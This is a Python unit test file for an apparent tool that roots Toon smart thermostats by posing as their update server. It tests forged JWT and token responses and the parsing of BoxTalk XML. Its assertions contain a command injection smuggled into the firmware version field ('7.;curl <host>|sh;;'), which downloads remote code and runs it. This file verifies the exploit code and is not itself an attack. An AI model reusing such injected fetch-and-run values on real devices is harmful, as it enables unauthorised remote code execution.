import base64
import json
import unittest
import xml.etree.ElementTree as ET

from toon_root.protocol import (
    make_activation_info_response,
    make_check_firmware,
    make_fake_jwt,
    make_register_response,
    make_token_body,
    make_upgrade_response,
    parse_boxtalk_xml,
    parse_get_upgrade_details,
)


class ProtocolTests(unittest.TestCase):
    def test_make_fake_jwt_and_token_body(self):
        token = make_fake_jwt(now=1700000000)
        parts = token.split(".")
        self.assertEqual(len(parts), 3)
        padded = parts[1] + "=" * (-len(parts[1]) % 4)
        claims = json.loads(base64.urlsafe_b64decode(padded).decode("utf-8"))
        self.assertEqual(claims["iat"], 1700000000)
        self.assertEqual(claims["exp"], 1700000060)
        self.assertEqual(claims["agreements"], ["SoftwareUpdates"])

        body = json.loads(make_token_body(now=1700000000))
        self.assertEqual(body["token_type"], "Bearer")
        self.assertIn("access_token", body)

    def test_parse_boxtalk_xml_valid_and_malformed(self):
        xml = (
            '<action xmlns:u="http://schema.homeautomationeurope.com/quby" '
            'class="request" commonname="eneco-001-123456" requestid="REQ-42">'
            "<u:GetUpgrade/></action>"
        )
        cn, rid, action = parse_boxtalk_xml(xml)
        self.assertEqual(cn, "eneco-001-123456")
        self.assertEqual(rid, "REQ-42")
        self.assertEqual(action, "GetUpgrade")

        malformed = '<action commonname="toon99" requestid="7"><u:RegisterQuby>'
        cn2, rid2, action2 = parse_boxtalk_xml(malformed)
        self.assertEqual(cn2, "toon99")
        self.assertEqual(rid2, "7")
        self.assertEqual(action2, "RegisterQuby")

    def test_xml_builders_produce_valid_escaped_xml(self):
        tricky_cn = 'eneco-"test"&<1>'
        tricky_rid = 'rid"9'

        for xml_str in (
            make_check_firmware(tricky_cn),
            make_upgrade_response(tricky_cn, tricky_rid, "192.168.99.10", 8081),
            make_activation_info_response(tricky_cn, tricky_rid),
            make_register_response(tricky_cn, tricky_rid),
        ):
            root = ET.fromstring(xml_str)
            self.assertEqual(root.attrib["destcommonname"], tricky_cn)

        upg_xml = make_upgrade_response("toon1", "55", "192.168.99.10", 8081)
        self.assertIn("7.;curl 192.168.99.10:8081|sh;;", upg_xml)
        self.assertIn("<DoUpgrade>true</DoUpgrade>", upg_xml)

        upg_80_xml = make_upgrade_response("toon1", "56", "192.168.8.165", 80)
        self.assertIn("<Ver>7.;curl 192.168.8.165|sh;;</Ver>", upg_80_xml)

        upg_rt_xml = make_upgrade_response("toon1", "57", "192.168.8.165", 80, inject_host="r.t")
        self.assertIn("<Ver>7.;curl r.t|sh;;</Ver>", upg_rt_xml)

        upg_11_xml = make_upgrade_response("toon1", "58", "192.168.8.165", 80, inject_host="1.1")
        self.assertIn("<Ver>7.;curl 1.1|sh;;</Ver>", upg_11_xml)

    def test_parse_get_upgrade_details_extracts_arch_ver_uuid_and_request_id(self):
        xml = (
            '<action class="invoke" uuid="qb-659916001600-1832A06REV:hcb_config" '
            'serviceid="urn:hcb-hae-com:serviceId:specific1" commonname="qb-659916001600-1832A06REV">'
            '<u:GetUpgrade xmlns:u="http://schema.homeautomationeurope.com/quby">'
            "<Arch>nxt</Arch><Flav>uni</Flav><Ver>4.9.25</Ver><requestId>754-0</requestId>"
            "</u:GetUpgrade></action>"
        )
        details = parse_get_upgrade_details(xml)
        self.assertEqual(details["commonname"], "qb-659916001600-1832A06REV")
        self.assertEqual(details["uuid"], "qb-659916001600-1832A06REV:hcb_config")
        self.assertEqual(details["requestid"], "754-0")
        self.assertEqual(details["arch"], "nxt")
        self.assertEqual(details["ver"], "4.9.25")


if __name__ == "__main__":
    unittest.main()
